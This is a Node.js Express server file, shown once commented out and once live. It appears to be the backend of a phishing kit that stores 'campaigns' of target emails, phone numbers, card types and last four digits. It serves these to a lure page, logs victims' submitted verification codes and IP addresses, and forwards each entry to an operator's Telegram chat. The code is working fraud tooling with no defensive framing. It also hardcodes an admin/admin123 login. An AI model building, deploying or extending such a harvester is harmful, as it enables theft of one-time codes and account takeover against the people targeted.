
// const express = require('express');
// const cors = require('cors');
// const bodyParser = require('body-parser');
// const path = require('path');
// const { v4: uuidv4 } = require('uuid');
// require('dotenv').config();

// const tgb = require('node-telegram-bot-api');
// const TelegramBot = tgb.default ? tgb.default : tgb; 
// const mongoose = require('mongoose');

// const app = express();
// const PORT = process.env.PORT || 3000;

// app.use(cors());
// app.use(bodyParser.json());
// app.set('trust proxy', 1);

// // --- MONGODB CONNECTION ---
// const connectDB = async () => {
//     try {
//         await mongoose.connect(process.env.DATABASE_URL);
//         console.log('✅ MongoDB Connected');
//     } catch (err) {
//         console.error('❌ MongoDB Connection Error:', err.message);
//     }
// };

// // --- DATABASE MODELS ---
// const CampaignSchema = new mongoose.Schema({
//     id: String,
//     email: String,
//     phoneNumber: String,  // ✅ ADDED PHONE NUMBER
//     cardType: String,
//     last4: String,
//     createdAt: { type: Date, default: Date.now }
// });

// const LogSchema = new mongoose.Schema({
//     id: String,
//     uid: String,
//     ip: String,
//     type: String,
//     data: Object,
//     targetName: String,
//     timestamp: Date
// });

// const campaignsModel = mongoose.model('Campaign', CampaignSchema);
// const logsModel = mongoose.model('Log', LogSchema);

// const configSchema = new mongoose.Schema({
//     botToken: String,
//     chatId: String
// });
// const configModel = mongoose.model('Config', configSchema);

// let bot = null;

// const escapeMarkdown = (text) => {
//     if (!text) return '';
//     return text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&');
// };

// const initBot = async () => {
//     try {
//         const config = await configModel.findOne();
//         if (config && config.botToken) {
//             bot = new TelegramBot(config.botToken, { polling: false });
//             console.log('✅ Bot Initialized');
            
//             if (config.chatId) {
//                 try {
//                     await bot.sendMessage(config.chatId, `🔌 **Bot Restarted** - Ready!`);
//                 } catch (err) {
//                     console.log('⚠️ Bot message failed:', err.message);
//                 }
//             }
//         }
//     } catch (e) {
//         console.error('Bot Init Exception:', e.message);
//     }
// };

// // --- ROUTES ---

// app.post('/api/admin/login', (req, res) => {
//     res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
// });

// app.post('/api/admin/config', async (req, res) => {
//     try {
//         const { botToken, chatId } = req.body;
//         await configModel.findOneAndUpdate({}, { botToken, chatId }, { upsert: true, new: true });
//         await initBot();
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.get('/api/admin/campaigns', async (req, res) => {
//     try {
//         const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
//         res.json(campaigns);  // Returns all fields including phoneNumber
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.get('/api/admin/logs', async (req, res) => {
//     try {
//         const logs = await logsModel.find().sort({ timestamp: -1 });
//         res.json(logs);
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.delete('/api/admin/campaign/:id', async (req, res) => {
//     try {
//         await campaignsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.delete('/api/admin/logs/:id', async (req, res) => {
//     try {
//         await logsModel.deleteOne({ id: req.params.id });
//         res.json({ success: true });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.post('/api/admin/campaign', async (req, res) => {
//     try {
//         const { email, phoneNumber, cardType, last4 } = req.body;  // ✅ INCLUDES phoneNumber
//         const newCampaign = new campaignsModel({
//             id: uuidv4().substring(0, 8),
//             email,
//             phoneNumber,  // ✅ SAVE PHONE NUMBER
//             cardType,
//             last4
//         });
//         await newCampaign.save();
//         res.json({ success: true, id: newCampaign.id });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.get('/api/target/:uid', async (req, res) => {
//     try {
//         const campaign = await campaignsModel.findOne({ id: req.params.uid });
//         res.json({
//             email: campaign?.email || '',
//             phoneNumber: campaign?.phoneNumber || '',  // ✅ RETURN PHONE NUMBER
//             cardType: campaign?.cardType || '',
//             last4: campaign?.last4 || ''
//         });
//     } catch (err) {
//         res.status(500).json({ error: err.message });
//     }
// });

// app.post('/api/track/:uid', async (req, res) => {
//     try {
//         const { uid } = req.params;
//         const { type, data } = req.body || {};
        
//         const campaign = await campaignsModel.findOne({ id: uid });
//         const targetDisplayName = campaign?.phoneNumber || campaign?.email || 'Unknown';
        
//         const newLog = new logsModel({
//             id: Date.now().toString(),
//             uid,
//             ip: req.ip || 'Unknown',
//             type: type || 'UNKNOWN',
//             data: data || {},
//             targetName: targetDisplayName,
//             timestamp: new Date()
//         });
//         await newLog.save();

//         // Telegram Alert
//         const config = await configModel.findOne();
//         if (bot && config?.chatId) {
//             const safePhone = escapeMarkdown(campaign?.phoneNumber || '');
//             const safeEmail = escapeMarkdown(campaign?.email || '');
//             const targetMsg = safePhone || safeEmail || uid;
            
//             let msg = `🔍 **${type || 'UNKNOWN'}**\n🎯 Target: *${targetMsg}*\n💻 IP: ${escapeMarkdown(req.ip || 'Unknown')}`;

//             if (data?.code) {
//                 const attemptNum = data.attempt || 1;
//                 const statusText = attemptNum === 3 ? '✅ SUCCESS' : '❌ FAILED';
//                 msg += `\n\n💠 Code: *${escapeMarkdown(String(data.code))}*\n🔢 Attempt: ${attemptNum}/3 - ${statusText}`;
//             }

//             bot.sendMessage(config.chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
//         }

//         res.json({ success: true });
//     } catch (err) {
//         console.error('Track Error:', err);
//         res.status(500).json({ error: err.message });
//     }
// });

// // Initialize MongoDB and Bot
// mongoose.connect(process.env.DATABASE_URL)
//     .then(() => {
//         console.log('✅ Connected to MongoDB');
//         initBot();
//     })
//     .catch(err => console.error('❌ MongoDB Error:', err));

// app.listen(PORT, () => {
//     console.log(`✅ Server running on PORT ${PORT}`);
// });



const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const path = require('path');
const { v4: uuidv4 } = require('uuid');
require('dotenv').config();

const tgb = require('node-telegram-bot-api');
const TelegramBot = tgb.default ? tgb.default : tgb; 
const mongoose = require('mongoose');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(bodyParser.json());
app.set('trust proxy', 1);

// --- MONGODB CONNECTION ---
const connectDB = async () => {
    try {
        await mongoose.connect(process.env.DATABASE_URL);
        console.log('✅ MongoDB Connected');
    } catch (err) {
        console.error('❌ MongoDB Connection Error:', err.message);
    }
};

// --- DATABASE MODELS ---
// ✅ SCHEMA FIX: Added default: '' to force save phoneNumber field
const CampaignSchema = new mongoose.Schema({
    id: String,
    email: String,
    phoneNumber: { type: String, default: '' },  // ✅ FIXED: Forces Mongoose to save empty strings
    cardType: String,
    last4: String,
    createdAt: { type: Date, default: Date.now }
});

const LogSchema = new mongoose.Schema({
    id: String,
    uid: String,
    ip: String,
    type: String,
    data: Object,
    targetName: String,
    timestamp: Date
});

const campaignsModel = mongoose.model('Campaign', CampaignSchema);
const logsModel = mongoose.model('Log', LogSchema);

const configSchema = new mongoose.Schema({
    botToken: String,
    chatId: String
});
const configModel = mongoose.model('Config', configSchema);

let bot = null;

const escapeMarkdown = (text) => {
    if (!text) return '';
    return text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&');
};

const initBot = async () => {
    try {
        const config = await configModel.findOne();
        if (config && config.botToken) {
            bot = new TelegramBot(config.botToken, { polling: false });
            console.log('✅ Bot Initialized');
            
            if (config.chatId) {
                try {
                    await bot.sendMessage(config.chatId, `🔌 **Bot Restarted** - Ready!`);
                } catch (err) {
                    console.log('⚠️ Bot message failed:', err.message);
                }
            }
        }
    } catch (e) {
        console.error('Bot Init Exception:', e.message);
    }
};

// --- ROUTES ---

app.post('/api/admin/login', (req, res) => {
    res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
});

app.post('/api/admin/config', async (req, res) => {
    try {
        const { botToken, chatId } = req.body;
        await configModel.findOneAndUpdate({}, { botToken, chatId }, { upsert: true, new: true });
        await initBot();
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/admin/campaigns', async (req, res) => {
    try {
        const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
        res.json(campaigns);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/admin/logs', async (req, res) => {
    try {
        const logs = await logsModel.find().sort({ timestamp: -1 });
        res.json(logs);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.delete('/api/admin/campaign/:id', async (req, res) => {
    try {
        await campaignsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.delete('/api/admin/logs/:id', async (req, res) => {
    try {
        await logsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/admin/campaign', async (req, res) => {
    try {
        const { email, phoneNumber, cardType, last4 } = req.body;  
        
        // ✅ DEBUG: Log exactly what's being saved
        console.log('📝 Saving Campaign:', {
            email,
            phoneNumber,
            phoneNumberType: typeof phoneNumber,  // Should be 'string'
            phoneNumberLength: phoneNumber?.length || 0,  // Should be > 0
            cardType,
            last4
        });

        const newCampaign = new campaignsModel({
            id: uuidv4().substring(0, 8),
            email,
            phoneNumber,  // ✅ Now saves due to { default: '' }
            cardType,
            last4
        });
        
        await newCampaign.save();
        res.json({ success: true, id: newCampaign.id });
    } catch (err) {
        console.error('📝 Save Error:', err);
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/target/:uid', async (req, res) => {
    try {
        const campaign = await campaignsModel.findOne({ id: req.params.uid });
        res.json({
            email: campaign?.email || '',
            phoneNumber: campaign?.phoneNumber || '',  // ✅ Returns saved phone number
            cardType: campaign?.cardType || '',
            last4: campaign?.last4 || ''
        });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/track/:uid', async (req, res) => {
    try {
        const { uid } = req.params;
        const { type, data } = req.body || {};
        
        const campaign = await campaignsModel.findOne({ id: uid });
        const targetDisplayName = campaign?.phoneNumber || campaign?.email || 'Unknown';
        
        const newLog = new logsModel({
            id: Date.now().toString(),
            uid,
            ip: req.ip || 'Unknown',
            type: type || 'UNKNOWN',
            data: data || {},
            targetName: targetDisplayName,
            timestamp: new Date()
        });
        await newLog.save();

        // Telegram Alert
        const config = await configModel.findOne();
        if (bot && config?.chatId) {
            const safePhone = escapeMarkdown(campaign?.phoneNumber || '');
            const safeEmail = escapeMarkdown(campaign?.email || '');
            const targetMsg = safePhone || safeEmail || uid;
            
            let msg = `🔍 **${type || 'UNKNOWN'}**\n🎯 Target: *${targetMsg}*\n💻 IP: ${escapeMarkdown(req.ip || 'Unknown')}`;

            if (data?.code) {
                const attemptNum = data.attempt || 1;
                const statusText = attemptNum === 3 ? '✅ SUCCESS' : '❌ FAILED';
                msg += `\n\n💠 Code: *${escapeMarkdown(String(data.code))}*\n🔢 Attempt: ${attemptNum}/3 - ${statusText}`;
            }

            bot.sendMessage(config.chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
        }

        res.json({ success: true });
    } catch (err) {
        console.error('Track Error:', err);
        res.status(500).json({ error: err.message });
    }
});

// Initialize MongoDB and Bot
mongoose.connect(process.env.DATABASE_URL)
    .then(() => {
        console.log('✅ Connected to MongoDB');
        initBot();
    })
    .catch(err => console.error('❌ MongoDB Error:', err));

app.listen(PORT, () => {
    console.log(`✅ Server running on PORT ${PORT}`);
});
